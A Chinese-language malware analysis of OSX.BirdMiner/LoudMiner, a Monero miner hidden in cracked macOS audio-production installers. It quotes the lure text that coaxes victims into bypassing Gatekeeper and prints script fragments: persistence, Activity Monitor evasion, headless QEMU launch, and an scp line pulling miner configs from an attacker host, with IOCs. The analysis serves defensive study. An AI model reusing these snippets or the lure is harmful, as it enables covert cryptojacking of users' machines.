# [事件] OSX.BirdMiner寄生破解版Ableton音乐制作PKG安装器附带说明文档手把手诱导进入安全设置点Open Anyway案

* **攻击类型**：高危权限诱导 · 盗版软件投毒与 `Instructions.txt` 手把手引导手动绕过 Gatekeeper + QEMU 虚拟化隐蔽挖矿（OSX.BirdMiner / OSX.LoudMiner）
* **活跃时间与地区**：2018 年 8 月 24 日（域名注册并上传首个窗口端样本）至 2019 年 6 月（ESET 与 Malwarebytes 集中披露）· 全球数字音频制作（DAW/VST）群体 · 单一 WordPress 盗版分发站共上架 **137 款**涉毒 VST 软件（macOS **95 款**、Windows **42 款**），依托 **29 台**外部 HTTP 下载服务器分发
* **涉事软件与样本**：
  * **伪装盗版软件**：`Ableton.Live.10.Suite.v10.1.dmg`（内部未签名安装器 `Ableton Live Suite 10.1.pkg`）、`Virtual_DJ_8_Pro_Infinity_macOS.pkg`、`Native Instruments Massive Installer.pkg`、`Massive_v1.5.5_Installer_macOS.dmg`、`Native_Instruments_Effects_Series_Mod_Pack.dmg`、`Spectrasonics_Omnisphere_2.5_OSx.dmg`、`Lennar_Digital_Sylenth1_2.2.1.dmg`、`Polyverse.Music.Manipulator.v1.0.1.macOS.dmg`、`Propellerhead Reason`、`Sylenth1`、`Nexus`、`Reaktor 6`、`AutoTune` 等共 95 款 macOS 盗版音频制作软件（以及 42 款 Windows 对应盗版安装包）
  * **恶意家族**：`OSX.BirdMiner` / `OSX.LoudMiner`（ESET 检测名 `OSX/LoudMiner.A`、`OSX/LoudMiner.B`、`OSX/LoudMiner.C`、`Win32/LoudMiner.A`）；内置基于 Tiny Core Linux 9.0 的 `XMRig` 门罗币矿机
  * **分发站点与外部下载/控制基础设施**：
    * 盗版索引站：`vstcrack[.]com`（`137[.]74.151.144`）
    * 外部下载域名与 IP：`d-d[.]host`（`185[.]112.158.44`）、`d-d[.]live`（`185[.]112.156.227`）、`d-d[.]space`（`185[.]112.157.79`）、`m-m[.]icu`（`185[.]112.157.118`）及 `185[.]112.156-158.*` 网段共 25 个独立 IP
    * SCP 更新服务器：`aly001[.]hopto.org`（`192[.]210.200.87:22`）、`system-update[.]is`（`145[.]249.104.109:5100`）
    * 矿池与 C2 通信：`system-update[.]info`（`185[.]193.126.114:443/8080`）、`system-check[.]services`（`82[.]221.139.161:8080`）
  * **高危权限与驻留位置**：诱导用户绕过 Gatekeeper 并输入管理员凭据获取 `root` 权限；写入 `/Library/LaunchDaemons/`（如 `com.decker.plist`、`com.tractableness.plist` 或 v1 固定命名 `com.modulesys.qemuservice.plist` 等）、`/usr/local/bin/`、`/Library/Application Support/`
  * **样本哈希（SHA-1，ESET 披露）**：
    * `71030028c4e1b844c85138bd77ddea96a190ec2c`（`Virtual_DJ_8_Pro_Infinity_macOS.pkg`，v1）
    * `32c80edcec4f7bb3b494e8949c6f2014b7f5db65`（`Native Instruments Massive Installer.pkg`，v1）
    * `7dc9f8ca07cd8e0247cf15cd8d2da2190a02fc90`（`Massive_v1.5.5_Installer_macOS.dmg`，v2）
    * `0b40bd0754637d5be2ada760ff0ecfda7afe03d7`（`Native_Instruments_Effects_Series_Mod_Pack.dmg`，v2）
    * `88efc767a32299e922f1b841f828d584585e2161`（`Spectrasonics_Omnisphere_2.5_OSx.dmg`，v3）
    * `e9c9d17d006fb03d67b736c0826df0af8ca6d5fd`（`Lennar_Digital_Sylenth1_2.2.1.dmg`，v3）
    * `39a7e86368f0e68a86cce975fd9d8c254a86ed93`（`data_installer.pkg` / v2 `z1.qcow2`）
    * `b676fdf3ece1ac4f96a2ff3abc7df31c7b867fb9`（v3 加密镜像 `do.dmg`）；`59026ffa1aa7b60e5058a0795906d107170b9e0f`（v3 `z1.qcow2`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：盗版音频制作站大规模投毒与大容量伪装分发

* **行为序列与强迫交互**：
  1. 攻击者于 2018 年 8 月 24 日注册 WordPress 站点 `vstcrack[.]com` 并挂载 29 台外部下载服务器，批量上架多达 137 款破解版音频处理与合成器插件（包含 95 款 macOS 版本，如 `Ableton Live 10 Suite`、`Polyverse Music Manipulator`、`Sylenth1`、`Omnisphere 2.5` 等），同时站点管理员评论区由攻击者以 `"admin"` 身份持续互动维护可信度。
  2. 数字音频制作软件与音色库本身动辄数 GB 且运行时天然占用高 CPU 算力，攻击者利用这一行业特征，将完整的 QEMU 虚拟化程序与 Tiny Core Linux 虚拟机镜像（单个镜像约 527 MB）夹带进看似正常的 `Ableton.Live.10.Suite.v10.1.dmg` 安装包中，使体积膨胀毫不起眼。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（仅在站点页面提供破解版下载链接与管理员评论回复）。

#### 阶段 2：无签名 PKG 触发拦截后借助 `Instructions.txt` 指导手拆 Gatekeeper

* **行为序列与强迫交互**：
  1. 受害者下载并挂载 `Ableton.Live.10.Suite.v10.1.dmg` 后，尝试双击运行其中的无签名安装包 `Ableton Live Suite 10.1.pkg`。
  2. 由于安装包未携带合法 Apple 开发者签名，macOS Gatekeeper 自动弹出阻止提示，告知文件来自“未识别的开发者”（unidentified developer）。
  3. 攻击者在 DMG 映像同级目录特意附带一份名为 `Instructions.txt` 的安装说明文本，预判系统拦截弹窗并“贴心”给出分步绕过教程，诱导受害者主动进入系统安全设置手动点击“仍要打开”（Open Anyway）放行恶意安装器。
* **真实诱骗原话 / 界面文案**：

> **【随盘安装说明文本（`Instructions.txt` Gatekeeper 手动绕过话术）】**
> * `Important note: If you receive the following message: "Can't be opened because it is from an unidentified developer." Go into: "System Preferences" > "Security and Privacy" > "General" and "Allow" the installation with "Open Anyway".`（重要提示：如果您收到以下消息：“无法打开，因为它来自身份不明的开发者。”请进入：“系统偏好设置” > “安全性与隐私” > “通用”，并点击“仍要打开”以“允许”安装。）

#### 阶段 3：伪造正版软件安装向导骗取管理员密码完成 root 级驻留

* **行为序列与强迫交互**：
  1. 受害者按 `Instructions.txt` 指示点击“仍要打开”后，标准 macOS 安装器窗口顺利弹出，要求输入管理员用户名与密码以完成软件安装。
  2. 攻击者先安装矿机载荷（如 v2 中的 `data_installer.pkg`，v3 中甚至通过带硬编码口令 `'VeryEasyPass123!'` 的加密映像 `do.dmg` 挂载 `datainstallero.pkg`），随后才安装真正的盗版 VST 软件并删除矿机安装临时文件，令受害者确信安装过程完全正常。
  3. 取得 `root` 权限后，安装器向 `/Library/LaunchDaemons/` 写入多个配置了 `RunAtLoad = 1` 与 `KeepAlive = 1` 的系统级守护进程 plist（例如 Objective-See 实测样本中的 `com.decker.plist` 与 `com.tractableness.plist`），并向 `/usr/local/bin/` 复制 QEMU 二进制文件（如随机重命名的 `voteen`）、Linux QCOW2 镜像（如 `archfounder`）及控制脚本（如 `vicontiel`、`Tortulaceae`）。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（系统安装器提权认证）】**
> * 原文指出恶意安装器 `Ableton Live Suite 10.1.pkg` 启动后率先弹窗请求用户输入管理员凭据以获取 `root` 权限（"when the application installer (`Ableton Live Suite 10.1.pkg`) is executed it will first request the user’s credentials"），并先于正版 VST 软件静默部署恶意守护进程。

#### 阶段 4：后台双实例启动 QEMU Linux 虚拟机隐蔽挖矿与避让反侦测

* **行为序列与强迫交互**：
  1. 守护进程在系统启动或运行后加载 `/usr/local/bin/` 中的壳脚本，在完全无图形界面（`-display none`）及 Apple Hypervisor 框架硬件加速（`-M accel=hvf` / `-accel hvf,thread=multi -smp cpus=2`）模式下拉起最多两个 Tiny Core Linux 9.0 虚拟机（v1/v2 默认分配每实例 1 核 128MB 内存，Objective-See 样本中见 `-m 3G` 2 核参数）。
  2. 虚拟机内部 `/opt/bootlocal.sh` 自动执行 `idgenerator`、`xmrig_update`、`ccommand_update`、`ccommand` 与 `xmrig`，通过 SCP 定期从 `system-update[.]is` 或 `aly001[.]hopto.org` 更新 `config.json` 及矿机程序，持续连接 `system-update[.]info` 与 `system-check[.]services`（TCP 443/8080 端口）挖掘门罗币（Monero）。
  3. 为规避用户排查，宿主机上的监控脚本（如 `cpumonitor` / `vicontiel` / `Tortulaceae`）会持续检测是否正在运行 `"Activity Monitor"`（活动监视器）：一旦检测到用户打开活动监视器，脚本立即执行 `launchctl unload -w` 卸载挖矿守护进程并休眠（如 `sleep 900`）；同时通过 `ioreg -c IOHIDSystem` 检测空闲时长（大于 2 分钟启动挖矿）及总 CPU 占用率（未空闲且占用率高于 85% 时停止挖矿）。
  4. 尽管如此，仍有大量受害者因 `qemu-system-x86_64` 与 `tools-service` 进程长期占满 CPU 而在 Apple 官方支持论坛及技术社区发帖求助（如论坛用户 `"Macloni"` 反馈从 BT 站下载 Ableton Live 10 后出现以 root 运行、持续占用高 CPU 的 `qemu-system-x86_64` 与 `tools-service` 进程，最终不得不重装系统）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段施害方具体界面话术。

---

### 真实样本静态逆向与代码对抗特征

* **持久化 LaunchDaemon 与随机化命名策略（v1 → v2 → v3 演进）**：
  * **v1**：直接部署固定命名的 `/Library/Application Support/.Qemusys`、`/Library/Application Support/.System-Monitor`、`/usr/local/bin/.Tools-Service` 与 `/Library/LaunchDaemons/` 下的 `com.modulesys.qemuservice.plist`、`com.buildtools.system-monitor.plist`、`com.buildtools.tools-service.plist`、`com.systools.cpumonitor.plist`。
  * **v2/v3**：先在预安装脚本检测并卸载清除 v1（甚至执行 `rm -rf /usr/local/*`），随后利用 `randwd` 生成随机文件名（如 Objective-See 样本生成的 `com.decker.plist` → `/usr/local/bin/vicontiel` 与 `com.tractableness.plist` → `/usr/local/bin/Tortulaceae`）；v3 更将载荷藏于加密 DMG `do.dmg` 内以混淆静态扫描：

```bash
printf '%s\0' 'VeryEasyPass123!' | hdiutil attach -noverify /Users/Shared/instapack/do.dmg -stdinpass
```

* **活动监视器避让与无头 QEMU 启动指令**：
  * 宿主机脚本结合 `pgrep "Activity Monitor"` 与 `sysctl` / `ioreg` 实现按需启停：

```bash
# Activity Monitor 检测与卸载（Objective-See 实样 /usr/local/bin/vicontiel）
pgrep "Activity Monitor"
if [ $? -eq 0 ]; then
 launchctl unload -w /Library/LaunchDaemons/com.tractableness.plist
 sleep 900
else
 launchctl load -w /Library/LaunchDaemons/com.tractableness.plist
fi
```

```bash
# 硬件加速无界面拉起 QEMU Tiny Core Linux（Objective-See 实样）
/usr/local/bin/voteen -m 3G -accel hvf,thread=multi -smp cpus=2 --cpu host /usr/local/bin/archfounder -display none
```

```bash
# ESET v1 qemuservice 启动脚本与空闲/CPU阈值判断命令
/usr/local/bin/qemu-system-x86_64 -M accel=hvf --cpu host /Library/Application\ Support/.Qemusys/sys00_1-disk001.qcow2 -display none
ioreg -c IOHIDSystem | awk '/HIDIdleTime/ {print $NF/1000000000; exit}'
ps -A -o %cpu | awk '{s+=$1} END {print s }'
sysctl hw.logicalcpu |awk '{print $2 }'
```

* **Tiny Core Linux 虚拟机内部自动更新与矿机拉起链**：
  * 虚拟机通过内置 SSH 密钥对 `/root/.ssh/{id_rsa, id_rsa.pub}` 与 `/opt/bootlocal.sh` 实现无用户登录状态下自启动与每日 SCP 热更新：

```sh
# /opt/bootlocal.sh
/mnt/sda1/tools/bin/idgenerator 2>&1 > /dev/null
/mnt/sda1/tools/bin/xmrig_update 2>&1 > /dev/null
/mnt/sda1/tools/bin/ccommand_update 2>&1 > /dev/null
/mnt/sda1/tools/bin/ccommand 2>&1 > /dev/null
/mnt/sda1/tools/bin/xmrig
```

```sh
# /mnt/sda1/tools/bin/xmrig_update
#!/bin/sh
ping -w 40 127.0.0.1
cd /mnt/sda1/tools/bin/ && scp -P 5100 -C -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null x01@system-update.is:ctrl/cowboinvox`date +%Y%m%d` config.json.new && mv config.json config.json.bkp && mv config.json.new config.json
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [The Mac Malware of 2019: OSX.BirdMiner Cracked Ableton PKG & Instructions.txt Gatekeeper Bypass - Objective-See](https://objective-see.org/blog/blog_0x53.html)
  * [LoudMiner & BirdMiner: Cross-Platform QEMU Virtual Machine Mining in Cracked macOS VST Software - ESET](https://www.eset.com/blog/en/research/loudminer-mining-cracked-vst-software)
